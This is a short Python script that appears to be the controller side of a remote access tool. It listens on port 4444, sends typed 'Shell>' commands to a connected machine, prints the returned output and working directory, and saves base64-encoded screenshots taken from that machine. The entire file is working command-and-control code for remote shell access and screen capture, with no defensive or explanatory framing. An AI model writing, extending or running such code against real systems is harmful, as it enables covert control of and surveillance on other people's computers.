import socket
import base64

HOST = "0.0.0.0"  # Listen on all interfaces
PORT = 4444
SEPARATOR = "<sep>"
HEADER_SIZE = 8

def send_message(sock, message):
    if isinstance(message, str):
        message = message.encode()
    header = f"{len(message):<{HEADER_SIZE}}".encode()
    sock.send(header + message)

def recv_message(sock):
    header = sock.recv(HEADER_SIZE)
    if not header:
        return None
    msg_len = int(header.decode().strip())
    return sock.recv(msg_len).decode()

def handle_client(conn):
    print(f"New connection from {addr[0]}")
    try:
        while True:
            cmd = input("Shell> ").strip()
            if not cmd:
                continue

            send_message(conn, cmd)
            if cmd.lower() == "exit":
                break

            if cmd.lower().startswith("custom_"):
                response = recv_message(conn)
                if cmd == "custom_screenshot" and len(response) > 100:
                    with open("screenshot.png", "wb") as f:
                        f.write(base64.b64decode(response))
                    print("Screenshot saved!")
                else:
                    print(response)
                continue

            full_response = recv_message(conn)
            if SEPARATOR in full_response:
                output, cwd = full_response.split(SEPARATOR)
                print(f"\n[Output]\n{output}\n[Working Dir: {cwd}]")
            else:
                print(full_response)

    except Exception as e:
        print(f"Error: {e}")
    finally:
        conn.close()

if __name__ == "__main__":
    with socket.socket() as s:
        s.bind((HOST, PORT))
        s.listen(1)
        print(f"Listening on {HOST}:{PORT}...")
        conn, addr = s.accept()
        handle_client(conn)